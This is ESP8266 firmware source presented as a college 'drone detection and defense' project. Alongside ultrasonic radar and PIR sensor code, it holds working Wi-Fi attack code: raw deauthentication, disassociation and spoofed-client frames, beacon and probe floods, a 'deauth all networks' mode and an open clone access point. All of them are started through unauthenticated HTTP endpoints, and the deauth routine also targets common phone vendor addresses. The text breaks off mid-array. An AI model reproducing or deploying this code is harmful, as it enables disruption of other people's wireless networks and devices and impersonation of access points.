/*
 * ============================================================================
 * DRONE DETECTION & DEFENSE SYSTEM - ESP8266 FIRMWARE
 * ============================================================================
 * Engineering College Project
 *
 * Hardware:
 * - NodeMCU ESP8266
 * - HC-SR04 Ultrasonic Sensor
 * - PIR Motion Sensor
 * - MG996R Servo Motor
 * - I2C LCD 16x2/20x4
 *
 * LEGAL: Educational use only in authorized environments
 * ============================================================================
 */

#include <ESP8266WiFi.h>
#include <ESP8266WebServer.h>
#include <ESP8266HTTPClient.h>
#include <Servo.h>

// ============================================================================
// PIN DEFINITIONS
// ============================================================================
#define SERVO_PIN       D4      // GPIO2 - Servo control
#define TRIG_PIN        D5      // GPIO14 - Ultrasonic trigger
#define ECHO_PIN        D6      // GPIO12 - Ultrasonic echo
#define PIR_PIN         D7      // GPIO13 - PIR sensor
#define BUZZER_PIN      D8      // GPIO15 - Buzzer (optional)
#define LED_ALERT_PIN   D0      // GPIO16 - Alert LED


// ============================================================================
// CONFIGURATION
// ============================================================================
const char* AP_SSID = "DroneDefense_AP";
const char* AP_PASS = "defense123";

// Server settings
const char* SERVER_IP = "192.168.4.2";  // Laptop IP when connected to AP
const int SERVER_PORT = 5000;

// Radar settings
#define RADAR_STEP          2
#define MAX_DISTANCE        100     // cm (1 meter ultrasonic range)
#define DETECTION_THRESHOLD 80      // cm - objects closer than this trigger alert
#define CRITICAL_DISTANCE   30      // cm - very close object, loud alarm
#define WARNING_DISTANCE    50      // cm - warning beep

// Configurable radar delay (can be changed from web)
int radarDelay = 50;  // Default 50ms (adjustable 10-500ms)

// Configurable radar range (180° servo)
int radarMinAngle = 0;
int radarMaxAngle = 180;

// Deauth settings
#define DEAUTH_FRAME_COUNT  100
#define DEAUTH_DELAY        1

// Attack modes
#define ATTACK_NONE         0
#define ATTACK_DEAUTH       1
#define ATTACK_BEACON       2
#define ATTACK_PROBE        3
#define ATTACK_DEAUTH_ALL   4
#define ATTACK_CLONE        5

// Beacon flood settings
#define BEACON_SSID_COUNT   20
#define BEACON_INTERVAL     1

// ============================================================================
// GLOBAL OBJECTS
// ============================================================================
ESP8266WebServer server(80);
Servo radarServo;

// ============================================================================
// STATE VARIABLES
// ============================================================================
struct RadarData {
    int angle;
    int distance;
    unsigned long timestamp;
};

struct DetectedObject {
    int angle;
    int distance;
    int width;      // Approximate width in degrees
    bool isMoving;
    unsigned long lastSeen;
};

// Radar state
int currentAngle = 0;  // Start at min angle, not center
int sweepDirection = 1;  // Start going up
bool radarEnabled = true;
RadarData radarBuffer[181];  // 0-180 degrees
int radarBufferIndex = 0;

// Detection state
DetectedObject detectedObjects[10];
int objectCount = 0;
bool pirTriggered = false;
unsigned long lastPirTrigger = 0;

// WiFi scanning
struct WiFiNetwork {
    String ssid;
    String bssid;
    int channel;
    int rssi;
    bool isDrone;
};
WiFiNetwork networks[50];
int networkCount = 0;

// Attack state
int attackMode = ATTACK_NONE;
bool deauthEnabled = false;
String targetBSSID = "";
int targetChannel = 1;
String cloneSSID = "";
int beaconChannel = 1;

// Beacon flood fake SSIDs
String beaconSSIDs[BEACON_SSID_COUNT] = {
    "DJI_Phantom_Pro",
    "MAVIC_AIR_2S",
    "FPV_Racing_Drone",
    "Parrot_ANAFI",
    "Autel_EVO_II",
    "Skydio_2",
    "Holy_Stone_HS720",
    "DJI_Mini_3_Pro",
    "FIMI_X8SE",
    "Hubsan_Zino",
    "FREE_WIFI_DRONE",
    "DroneNet_5G",
    "UAV_Control_Link",
    "RC_Drone_Access",
    "FlyHigh_Network",
    "AerialView_WiFi",
    "QuadCopter_Net",
    "DroneZone_Free",
    "SkyPilot_Connect",
    "WingSpan_WiFi"
};

// System state
bool systemArmed = true;
int alertLevel = 0;  // 0=none, 1=low, 2=medium, 3=high
unsigned long lastServerUpdate = 0;
unsigned long lastLcdUpdate = 0;

// ============================================================================
// 802.11 FRAME STRUCTURES FOR ATTACKS
// ============================================================================

// Deauthentication frame (Type 0, Subtype 12)
uint8_t deauthPacket[26] = {
    0xC0, 0x00,                         // Frame Control (Deauth)
    0x00, 0x00,                         // Duration
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Destination (Broadcast)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Source (Target AP)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID (Target AP)
    0x00, 0x00,                         // Sequence number
    0x07, 0x00                          // Reason code 7: Class 3 frame from nonassociated STA
};

// Disassociation frame (Type 0, Subtype 10) - more effective than deauth
uint8_t disassocPacket[26] = {
    0xA0, 0x00,                         // Frame Control (Disassoc)
    0x00, 0x00,                         // Duration
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Destination (Broadcast)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Source (Target AP)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID (Target AP)
    0x00, 0x00,                         // Sequence number
    0x08, 0x00                          // Reason code 8: Disassociated because sending STA is leaving
};

// Client-to-AP deauth (pretend to be client disconnecting)
uint8_t clientDeauthPacket[26] = {
    0xC0, 0x00,                         // Frame Control (Deauth)
    0x00, 0x00,                         // Duration
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Destination (AP)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Source (fake client)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID (AP)
    0x00, 0x00,                         // Sequence number
    0x01, 0x00                          // Reason code
};

// Common reason codes for variety
uint8_t reasonCodes[] = {
    0x01,  // Unspecified
    0x04,  // Disassociated due to inactivity
    0x05,  // Disassociated because AP is unable to handle all currently associated STAs
    0x06,  // Class 2 frame received from nonauthenticated STA
    0x07,  // Class 3 frame received from nonassociated STA
    0x08   // Disassociated because sending STA is leaving BSS
};

// Beacon frame template
uint8_t beaconPacket[109] = {
    0x80, 0x00, 0x00, 0x00,             // Frame Control, Duration
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Destination (Broadcast)
    0x01, 0x02, 0x03, 0x04, 0x05, 0x06, // Source (Random MAC)
    0x01, 0x02, 0x03, 0x04, 0x05, 0x06, // BSSID (Same as source)
    0x00, 0x00,                         // Sequence number
    // Fixed parameters (8 bytes)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Timestamp
    0x64, 0x00,                         // Beacon interval
    0x31, 0x04,                         // Capability info
    // Tagged parameters
    0x00, 0x20,                         // SSID tag (0x00) + length (32 max)
    // SSID goes here (32 bytes max)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    // Supported rates
    0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c,
    // Channel
    0x03, 0x01, 0x01,
    // RSN (WPA2)
    0x30, 0x14,
    0x01, 0x00,
    0x00, 0x0F, 0xAC, 0x04,
    0x01, 0x00, 0x00, 0x0F, 0xAC, 0x04,
    0x01, 0x00, 0x00, 0x0F, 0xAC, 0x02,
    0x00, 0x00
};

// Probe request template (simplified)
uint8_t probePacket[26] = {
    0x40, 0x00,                         // Frame Control (Probe Request)
    0x00, 0x00,                         // Duration
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Destination (Broadcast)
    0x01, 0x02, 0x03, 0x04, 0x05, 0x06, // Source (Random)
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // BSSID (Broadcast)
    0x00, 0x00,                         // Sequence
    0x00, 0x00                          // SSID (wildcard)
};

// ============================================================================
// SETUP
// ============================================================================
void setup() {
    Serial.begin(115200);
    Serial.println("\n\n========================================");
    Serial.println("DRONE DETECTION & DEFENSE SYSTEM");
    Serial.println("========================================\n");

    // Initialize pins
    pinMode(TRIG_PIN, OUTPUT);
    pinMode(ECHO_PIN, INPUT);
    pinMode(PIR_PIN, INPUT);
    pinMode(BUZZER_PIN, OUTPUT);
    pinMode(LED_ALERT_PIN, OUTPUT);

    digitalWrite(BUZZER_PIN, LOW);
    digitalWrite(LED_ALERT_PIN, LOW);

    // Initialize servo at start position
    radarServo.attach(SERVO_PIN);
    radarServo.write(radarMinAngle);
    currentAngle = radarMinAngle;
    sweepDirection = 1;
    delay(500);

    // Perform startup sweep
    startupSweep();

    // Setup WiFi Access Point
    setupWiFi();

    // Setup web server
    setupWebServer();

    // Initialize radar buffer
    for (int i = 0; i <= 180; i++) {
        radarBuffer[i].angle = i;
        radarBuffer[i].distance = MAX_DISTANCE;
        radarBuffer[i].timestamp = 0;
    }

    Serial.println("System initialized and ready!");
    Serial.println("Access Point: " + String(AP_SSID));
    Serial.println("IP Address: " + WiFi.softAPIP().toString());
}

// ============================================================================
// MAIN LOOP - OPTIMIZED FOR CONTINUOUS RADAR
// ============================================================================
void loop() {
    // Handle web server first (highest priority for responsiveness)
    server.handleClient();
    yield();

    // RADAR SWEEP - ALWAYS RUN WHEN ENABLED (highest priority after web)
    if (radarEnabled) {
        performRadarSweep();
    }

    // Read PIR sensor (non-blocking)
    checkPIR();

    // Process detections periodically (not every loop)
    static unsigned long lastDetectionProcess = 0;
    if (millis() - lastDetectionProcess > 200) {
        processDetections();
        lastDetectionProcess = millis();
    }

    // Handle attacks based on mode - with rate limiting
    static unsigned long lastAttack = 0;
    if (attackMode != ATTACK_NONE && millis() - lastAttack > 10) {
        lastAttack = millis();
        switch (attackMode) {
            case ATTACK_DEAUTH:
                if (targetBSSID.length() > 0) performDeauth();
                break;
            case ATTACK_BEACON:
                performBeaconFlood();
                break;
            case ATTACK_PROBE:
                performProbeFlood();
                break;
            case ATTACK_DEAUTH_ALL:
                performDeauthAll();
                break;
            case ATTACK_CLONE:
                // Clone AP runs via softAP, no continuous action needed
                break;
        }
        yield();
    }

    // Handle alerts periodically
    static unsigned long lastAlertCheck = 0;
    if (millis() - lastAlertCheck > 100) {
        handleAlerts();
        lastAlertCheck = millis();
    }

    // Yield to prevent watchdog reset
    yield();
}

// ============================================================================
// WIFI SETUP
// ============================================================================
void setupWiFi() {
    Serial.println("Setting up WiFi Access Point...");

    WiFi.mode(WIFI_AP_STA);
    WiFi.softAP(AP_SSID, AP_PASS);

    Serial.println("AP Started!");
    Serial.print("IP: ");
    Serial.println(WiFi.softAPIP());
}

// ============================================================================
// WEB SERVER SETUP
// ============================================================================
void setupWebServer() {
    // Main status endpoint
    server.on("/", HTTP_GET, handleRoot);
    server.on("/status", HTTP_GET, handleStatus);
    server.on("/radar", HTTP_GET, handleRadarData);
    server.on("/scan", HTTP_GET, handleWiFiScan);
    server.on("/deauth/start", HTTP_POST, handleDeauthStart);
    server.on("/deauth/stop", HTTP_GET, handleDeauthStop);

    // Additional attack endpoints
    server.on("/attack/beacon", HTTP_POST, handleBeaconFlood);
    server.on("/attack/probe", HTTP_POST, handleProbeFlood);
    server.on("/attack/deauth-all", HTTP_POST, handleDeauthAll);
    server.on("/attack/clone", HTTP_POST, handleCloneAP);
    server.on("/attack/stop", HTTP_GET, handleStopAllAttacks);
    server.on("/attack/status", HTTP_GET, handleAttackStatus);
    server.on("/arm", HTTP_GET, handleArm);
    server.on("/disarm", HTTP_GET, handleDisarm);
    server.on("/servo", HTTP_GET, handleServoControl);
    server.on("/radar-mode", HTTP_GET, handleRadarMode);
    server.on("/scan-single", HTTP_GET, handleSingleScan);
    server.on("/config", HTTP_POST, handleConfig);

    server.begin();
    Serial.println("HTTP server started");
}

// ============================================================================
// WEB HANDLERS
// ============================================================================
void handleRoot() {
    String html = "<!DOCTYPE html><html><head><title>Drone Defense ESP8266</title></head>";
    html += "<body><h1>Drone Defense System - ESP8266 Node</h1>";
    html += "<p>Status: " + String(systemArmed ? "ARMED" : "DISARMED") + "</p>";
    html += "<p>Radar: " + String(radarEnabled ? "ACTIVE" : "INACTIVE") + "</p>";
    html += "<p>Objects Detected: " + String(objectCount) + "</p>";
    html += "<p>Alert Level: " + String(alertLevel) + "</p>";
    html += "<p><a href='/status'>JSON Status</a></p>";
    html += "<p><a href='/radar'>Radar Data</a></p>";
    html += "<p><a href='/scan'>WiFi Scan</a></p>";
    html += "</body></html>";
    server.send(200, "text/html", html);
}

void handleStatus() {
    String response = "{";
    response += "\"armed\":" + String(systemArmed ? "true" : "false") + ",";
    response += "\"radarEnabled\":" + String(radarEnabled ? "true" : "false") + ",";
    response += "\"currentAngle\":" + String(currentAngle) + ",";
    response += "\"pirTriggered\":" + String(pirTriggered ? "true" : "false") + ",";
    response += "\"objectCount\":" + String(objectCount) + ",";
    response += "\"alertLevel\":" + String(alertLevel) + ",";
    response += "\"deauthActive\":" + String(deauthEnabled ? "true" : "false") + ",";
    response += "\"uptime\":" + String(millis() / 1000) + ",";
    response += "\"objects\":[";

    for (int i = 0; i < objectCount; i++) {
        if (i > 0) response += ",";
        response += "{\"angle\":" + String(detectedObjects[i].angle);
        response += ",\"distance\":" + String(detectedObjects[i].distance);
        response += ",\"moving\":" + String(detectedObjects[i].isMoving ? "true" : "false") + "}";
    }
    response += "]}";

    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", response);
}

void handleRadarData() {
    String response = "{\"angle\":" + String(currentAngle);
    response += ",\"direction\":" + String(sweepDirection);
    response += ",\"data\":[";

    // Send only recent data around current angle to save memory
    int start = max(0, currentAngle - 30);
    int end = min(179, currentAngle + 30);
    bool first = true;

    for (int i = start; i <= end; i++) {
        if (!first) response += ",";
        response += "{\"a\":" + String(radarBuffer[i].angle);
        response += ",\"d\":" + String(radarBuffer[i].distance) + "}";
        first = false;
    }
    response += "]}";

    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", response);
}

void handleWiFiScan() {
    scanWiFiNetworks();

    String response = "{\"count\":" + String(networkCount) + ",\"networks\":[";

    for (int i = 0; i < networkCount; i++) {
        if (i > 0) response += ",";
        response += "{\"ssid\":\"" + networks[i].ssid + "\"";
        response += ",\"bssid\":\"" + networks[i].bssid + "\"";
        response += ",\"channel\":" + String(networks[i].channel);
        response += ",\"rssi\":" + String(networks[i].rssi);
        response += ",\"isDrone\":" + String(networks[i].isDrone ? "true" : "false") + "}";
    }
    response += "]}";

    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", response);
}

void handleDeauthStart() {
    if (server.hasArg("bssid") && server.hasArg("channel")) {
        targetBSSID = server.arg("bssid");
        targetChannel = server.arg("channel").toInt();
        attackMode = ATTACK_DEAUTH;
        deauthEnabled = true;

        Serial.println("Deauth started on: " + targetBSSID + " CH:" + String(targetChannel));

        // Play attack alert sound
        playAttackAlert();

        server.sendHeader("Access-Control-Allow-Origin", "*");
        server.send(200, "application/json", "{\"status\":\"started\",\"target\":\"" + targetBSSID + "\",\"attack\":\"deauth\"}");
    } else {
        server.send(400, "application/json", "{\"error\":\"Missing bssid or channel\"}");
    }
}

void handleDeauthStop() {
    attackMode = ATTACK_NONE;
    deauthEnabled = false;
    targetBSSID = "";

    Serial.println("Deauth stopped");

    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", "{\"status\":\"stopped\"}");
}

// ============================================================================
// NEW ATTACK HANDLERS
// ============================================================================
void handleBeaconFlood() {
    int channel = 1;
    if (server.hasArg("channel")) {
        channel = server.arg("channel").toInt();
    }
    beaconChannel = constrain(channel, 1, 14);
    attackMode = ATTACK_BEACON;

    Serial.println("Beacon Flood started on channel " + String(beaconChannel));

    // Play attack alert sound
    playAttackAlert();

    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", "{\"status\":\"started\",\"attack\":\"beacon\",\"channel\":" + String(beaconChannel) + ",\"ssids\":" + String(BEACON_SSID_COUNT) + "}");
}

void handleProbeFlood() {
    int channel = 0;  // 0 = all channels
    if (server.hasArg("channel")) {
        channel = server.arg("channel").toInt();
    }
    beaconChannel = channel;
    attackMode = ATTACK_PROBE;

    Serial.println("Probe Flood started" + (channel > 0 ? " on channel " + String(channel) : " on all channels"));

    // Play attack alert sound
    playAttackAlert();

    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", "{\"status\":\"started\",\"attack\":\"probe\",\"channel\":" + String(channel) + "}");
}

void handleDeauthAll() {
    attackMode = ATTACK_DEAUTH_ALL;

    Serial.println("Deauth ALL networks started");

    // Play attack alert sound
    playAttackAlert();

    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", "{\"status\":\"started\",\"attack\":\"deauth_all\",\"targets\":" + String(networkCount) + "}");
}

void handleCloneAP() {
    if (server.hasArg("ssid")) {
        cloneSSID = server.arg("ssid");
        int channel = 6;
        if (server.hasArg("channel")) {
            channel = server.arg("channel").toInt();
        }

        // Setup clone AP
        WiFi.softAPdisconnect(true);
        delay(100);
        WiFi.softAP(cloneSSID.c_str(), "", channel);

        attackMode = ATTACK_CLONE;

        Serial.println("Clone AP started: " + cloneSSID + " on CH:" + String(channel));

        server.sendHeader("Access-Control-Allow-Origin", "*");
        server.send(200, "application/json", "{\"status\":\"started\",\"attack\":\"clone\",\"ssid\":\"" + cloneSSID + "\",\"channel\":" + String(channel) + "}");
    } else {
        server.send(400, "application/json", "{\"error\":\"Missing ssid parameter\"}");
    }
}

void handleStopAllAttacks() {
    attackMode = ATTACK_NONE;
    deauthEnabled = false;
    targetBSSID = "";
    cloneSSID = "";

    // Restore original AP
    WiFi.softAPdisconnect(true);
    delay(100);
    WiFi.softAP(AP_SSID, AP_PASS);

    Serial.println("All attacks stopped");

    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", "{\"status\":\"stopped\",\"attack\":\"none\"}");
}

void handleAttackStatus() {
    String response = "{";
    response += "\"mode\":" + String(attackMode) + ",";
    response += "\"active\":" + String(attackMode != ATTACK_NONE ? "true" : "false") + ",";

    switch (attackMode) {
        case ATTACK_NONE:
            response += "\"attack\":\"none\"";
            break;
        case ATTACK_DEAUTH:
            response += "\"attack\":\"deauth\",";
            response += "\"target\":\"" + targetBSSID + "\",";
            response += "\"channel\":" + String(targetChannel);
            break;
        case ATTACK_BEACON:
            response += "\"attack\":\"beacon\",";
            response += "\"ssids\":" + String(BEACON_SSID_COUNT) + ",";
            response += "\"channel\":" + String(beaconChannel);
            break;
        case ATTACK_PROBE:
            response += "\"attack\":\"probe\",";
            response += "\"channel\":" + String(beaconChannel);
            break;
        case ATTACK_DEAUTH_ALL:
            response += "\"attack\":\"deauth_all\",";
            response += "\"targets\":" + String(networkCount);
            break;
        case ATTACK_CLONE:
            response += "\"attack\":\"clone\",";
            response += "\"ssid\":\"" + cloneSSID + "\"";
            break;
    }
    response += "}";

    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", response);
}

void handleArm() {
    systemArmed = true;
    radarEnabled = true;
    Serial.println("System ARMED");
    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", "{\"armed\":true}");
}

void handleDisarm() {
    systemArmed = false;
    deauthEnabled = false;
    alertLevel = 0;
    Serial.println("System DISARMED");
    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", "{\"armed\":false}");
}

void handleServoControl() {
    if (server.hasArg("angle")) {
        int angle = server.arg("angle").toInt();
        angle = constrain(angle, 0, 180);
        Serial.println("Servo command: " + String(angle) + " degrees");
        radarServo.write(angle);
        currentAngle = angle;
        server.sendHeader("Access-Control-Allow-Origin", "*");
        server.send(200, "application/json", "{\"angle\":" + String(angle) + "}");
    } else {
        server.send(400, "application/json", "{\"error\":\"Missing angle\"}");
    }
}

void handleConfig() {
    // Handle configuration updates
    if (server.hasArg("rangeStart")) {
        radarMinAngle = constrain(server.arg("rangeStart").toInt(), 0, 179);
    }
    if (server.hasArg("rangeEnd")) {
        radarMaxAngle = constrain(server.arg("rangeEnd").toInt(), 1, 180);
    }
    if (server.hasArg("speed")) {
        radarDelay = constrain(server.arg("speed").toInt(), 10, 500);
        Serial.println("Radar speed set to: " + String(radarDelay) + "ms");
    }

    // Ensure valid range
    if (radarMinAngle >= radarMaxAngle) {
        radarMinAngle = 0;
        radarMaxAngle = 180;
    }

    Serial.println("Config updated - Range: " + String(radarMinAngle) + "-" + String(radarMaxAngle) + " Speed: " + String(radarDelay) + "ms");

    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", "{\"status\":\"ok\",\"rangeStart\":" + String(radarMinAngle) + ",\"rangeEnd\":" + String(radarMaxAngle) + ",\"speed\":" + String(radarDelay) + "}");
}

void handleRadarMode() {
    if (server.hasArg("mode")) {
        String mode = server.arg("mode");
        if (mode == "auto") {
            radarEnabled = true;
            Serial.println("Radar mode: AUTO");
        } else if (mode == "manual") {
            radarEnabled = false;
            Serial.println("Radar mode: MANUAL");
        }
        server.sendHeader("Access-Control-Allow-Origin", "*");
        server.send(200, "application/json", "{\"mode\":\"" + mode + "\",\"radarEnabled\":" + String(radarEnabled ? "true" : "false") + "}");
    } else {
        server.send(400, "application/json", "{\"error\":\"Missing mode parameter\"}");
    }
}

void handleSingleScan() {
    // Perform a single distance measurement at current angle
    int distance = measureDistance();

    // Store in radar buffer
    radarBuffer[currentAngle].distance = distance;
    radarBuffer[currentAngle].timestamp = millis();

    // Check for detection
    if (distance < DETECTION_THRESHOLD && systemArmed) {
        registerDetection(currentAngle, distance);
    }

    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", "{\"angle\":" + String(currentAngle) + ",\"distance\":" + String(distance) + "}");
}

// ============================================================================
// ULTRASONIC SENSOR - 1 METER RANGE
// ============================================================================
int measureDistance() {
    // Clear trigger
    digitalWrite(TRIG_PIN, LOW);
    delayMicroseconds(2);

    // Send pulse
    digitalWrite(TRIG_PIN, HIGH);
    delayMicroseconds(10);
    digitalWrite(TRIG_PIN, LOW);

    // Measure echo - timeout 6ms for 1m range (sound travels ~3.4mm/µs)
    long duration = pulseIn(ECHO_PIN, HIGH, 6000);

    if (duration == 0) {
        return MAX_DISTANCE;
    }

    // Calculate distance: distance = (duration * 0.0343) / 2
    int distance = duration / 58;  // Simplified: duration/58 = cm

    return constrain(distance, 2, MAX_DISTANCE);
}

// ============================================================================
// PIR SENSOR
// ============================================================================
void checkPIR() {
    int pirState = digitalRead(PIR_PIN);

    if (pirState == HIGH) {
        if (!pirTriggered) {
            pirTriggered = true;
            lastPirTrigger = millis();
            Serial.println("PIR Motion Detected!");

            if (systemArmed) {
                alertLevel = max(alertLevel, 1);
            }
        }
    } else {
        if (pirTriggered && millis() - lastPirTrigger > 3000) {
            pirTriggered = false;
        }
    }
}

// ============================================================================
// RADAR SWEEP - CONTINUOUS NON-BLOCKING
// ============================================================================
void performRadarSweep() {
    static unsigned long lastSweepTime = 0;
    unsigned long currentTime = millis();

    // Handle millis() overflow
    if (currentTime < lastSweepTime) {
        lastSweepTime = currentTime;
    }

    // Only sweep every radarDelay ms
    if (currentTime - lastSweepTime < (unsigned long)radarDelay) return;
    lastSweepTime = currentTime;

    // Calculate next angle
    int nextAngle = currentAngle + (sweepDirection * RADAR_STEP);

    // Change direction at configured limits - do this BEFORE setting angle
    if (nextAngle > radarMaxAngle) {
        nextAngle = radarMaxAngle;
        sweepDirection = -1;
    } else if (nextAngle < radarMinAngle) {
        nextAngle = radarMinAngle;
        sweepDirection = 1;
    }

    // Update current angle
    currentAngle = nextAngle;

    // Constrain to valid range
    currentAngle = constrain(currentAngle, radarMinAngle, radarMaxAngle);

    // Move servo
    radarServo.write(currentAngle);

    // Small delay for servo to start moving
    delayMicroseconds(100);

    // Measure distance
    int distance = measureDistance();

    // Store in buffer (bounds check)
    if (currentAngle >= 0 && currentAngle <= 180) {
        radarBuffer[currentAngle].distance = distance;
        radarBuffer[currentAngle].timestamp = currentTime;
    }

    // Check for detection and proximity alert
    if (distance < DETECTION_THRESHOLD && systemArmed) {
        registerDetection(currentAngle, distance);
        checkProximityAlert(distance);
    }

    // Yield to other tasks
    yield();
}

// ============================================================================
// DETECTION PROCESSING
// ============================================================================
void registerDetection(int angle, int distance) {
    // Check if this is a new object or existing
    bool found = false;

    for (int i = 0; i < objectCount; i++) {
        if (abs(detectedObjects[i].angle - angle) < 10) {
            // Update existing object
            detectedObjects[i].distance = distance;
            detectedObjects[i].lastSeen = millis();

            // Check if moving
            if (abs(detectedObjects[i].distance - distance) > 5) {
                detectedObjects[i].isMoving = true;
            }

            found = true;
            break;
        }
    }

    if (!found && objectCount < 10) {
        // New object
        detectedObjects[objectCount].angle = angle;
        detectedObjects[objectCount].distance = distance;
        detectedObjects[objectCount].width = RADAR_STEP;
        detectedObjects[objectCount].isMoving = pirTriggered;
        detectedObjects[objectCount].lastSeen = millis();
        objectCount++;

        Serial.println("New object detected at angle " + String(angle) + " distance " + String(distance));
    }
}

void processDetections() {
    // Remove stale detections
    unsigned long now = millis();

    for (int i = objectCount - 1; i >= 0; i--) {
        if (now - detectedObjects[i].lastSeen > 5000) {
            // Remove old detection
            for (int j = i; j < objectCount - 1; j++) {
                detectedObjects[j] = detectedObjects[j + 1];
            }
            objectCount--;
        }
    }

    // Update alert level based on detections
    if (objectCount > 0 && systemArmed) {
        // Check for close objects
        for (int i = 0; i < objectCount; i++) {
            if (detectedObjects[i].distance < 30) {
                alertLevel = 3;  // Critical
            } else if (detectedObjects[i].distance < 60) {
                alertLevel = max(alertLevel, 2);  // High
            } else {
                alertLevel = max(alertLevel, 1);  // Medium
            }
        }
    } else if (objectCount == 0) {
        alertLevel = 0;
    }
}

// ============================================================================
// WIFI SCANNING
// ============================================================================
void scanWiFiNetworks() {
    Serial.println("Scanning WiFi networks...");

    networkCount = WiFi.scanNetworks();

    if (networkCount > 50) networkCount = 50;

    for (int i = 0; i < networkCount; i++) {
        networks[i].ssid = WiFi.SSID(i);
        networks[i].bssid = WiFi.BSSIDstr(i);
        networks[i].channel = WiFi.channel(i);
        networks[i].rssi = WiFi.RSSI(i);

        // Heuristic drone detection based on common drone WiFi patterns
        String ssidLower = networks[i].ssid;
        ssidLower.toLowerCase();

        networks[i].isDrone = (
            ssidLower.indexOf("dji") >= 0 ||
            ssidLower.indexOf("drone") >= 0 ||
            ssidLower.indexOf("phantom") >= 0 ||
            ssidLower.indexOf("mavic") >= 0 ||
            ssidLower.indexOf("spark") >= 0 ||
            ssidLower.indexOf("tello") >= 0 ||
            ssidLower.indexOf("parrot") >= 0 ||
            ssidLower.indexOf("bebop") >= 0 ||
            ssidLower.indexOf("anafi") >= 0 ||
            ssidLower.indexOf("ardupilot") >= 0 ||
            ssidLower.indexOf("fpv") >= 0 ||
            ssidLower.indexOf("skydio") >= 0 ||
            ssidLower.indexOf("autel") >= 0 ||
            ssidLower.indexOf("rc-") >= 0 ||
            ssidLower.indexOf("uav") >= 0
        );
    }

    Serial.println("Found " + String(networkCount) + " networks");
}

// ============================================================================
// DEAUTHENTICATION ATTACK - ENHANCED
// Multi-vector attack: deauth + disassoc + client spoof
// ============================================================================
void performDeauth() {
    if (targetBSSID.length() != 17) return;

    // Parse BSSID
    uint8_t bssid[6];
    int values[6];

    if (sscanf(targetBSSID.c_str(), "%x:%x:%x:%x:%x:%x",
               &values[0], &values[1], &values[2],
               &values[3], &values[4], &values[5]) == 6) {

        for (int i = 0; i < 6; i++) {
            bssid[i] = (uint8_t) values[i];
        }

        // Switch to target channel
        wifi_set_channel(targetChannel);

        // === PHASE 1: Broadcast Deauth (AP -> All Clients) ===
        // Set target in deauth packet - broadcast to all
        memcpy(&deauthPacket[10], bssid, 6);  // Source = AP
        memcpy(&deauthPacket[16], bssid, 6);  // BSSID = AP
        // Destination stays broadcast (FF:FF:FF:FF:FF:FF)

        for (int i = 0; i < 30; i++) {
            deauthPacket[24] = reasonCodes[i % 6];  // Rotate reason codes
            deauthPacket[22] = (i * 10) & 0xFF;
            deauthPacket[23] = ((i * 10) >> 8) & 0xFF;
            wifi_send_pkt_freedom(deauthPacket, sizeof(deauthPacket), 0);
            delayMicroseconds(500);
        }

        // === PHASE 2: Disassociation Attack ===
        memcpy(&disassocPacket[10], bssid, 6);  // Source = AP
        memcpy(&disassocPacket[16], bssid, 6);  // BSSID = AP

        for (int i = 0; i < 30; i++) {
            disassocPacket[24] = reasonCodes[i % 6];
            disassocPacket[22] = (i * 10 + 100) & 0xFF;
            disassocPacket[23] = ((i * 10 + 100) >> 8) & 0xFF;
            wifi_send_pkt_freedom(disassocPacket, sizeof(disassocPacket), 0);
            delayMicroseconds(500);
        }

        // === PHASE 3: Client Spoof Deauth (Fake Clients -> AP) ===
        memcpy(&clientDeauthPacket[4], bssid, 6);   // Destination = AP
        memcpy(&clientDeauthPacket[16], bssid, 6);  // BSSID = AP

        for (int i = 0; i < 20; i++) {
            // Random fake client MAC
            clientDeauthPacket[10] = random(256);
            clientDeauthPacket[11] = random(256);
            clientDeauthPacket[12] = random(256);
            clientDeauthPacket[13] = random(256);
            clientDeauthPacket[14] = random(256);
            clientDeauthPacket[15] = random(256);

            clientDeauthPacket[22] = (i * 10 + 200) & 0xFF;
            clientDeauthPacket[23] = ((i * 10 + 200) >> 8) & 0xFF;
            wifi_send_pkt_freedom(clientDeauthPacket, sizeof(clientDeauthPacket), 0);
            delayMicroseconds(500);
        }

        // === PHASE 4: Unicast to common client MACs ===
        // Target common device OUIs (Apple, Samsung, etc.)
        uint8_t commonOUIs[][3] = {
            {0x00, 0x1A, 0x2B},  // Common
            {0xAC, 0xBC, 0x32},  // Apple
            {0x8C, 0x85, 0x90},  // Apple
            {0x54, 0x4E, 0x90},  // Samsung
            {0xCC, 0xFA, 0x00},  // DJI
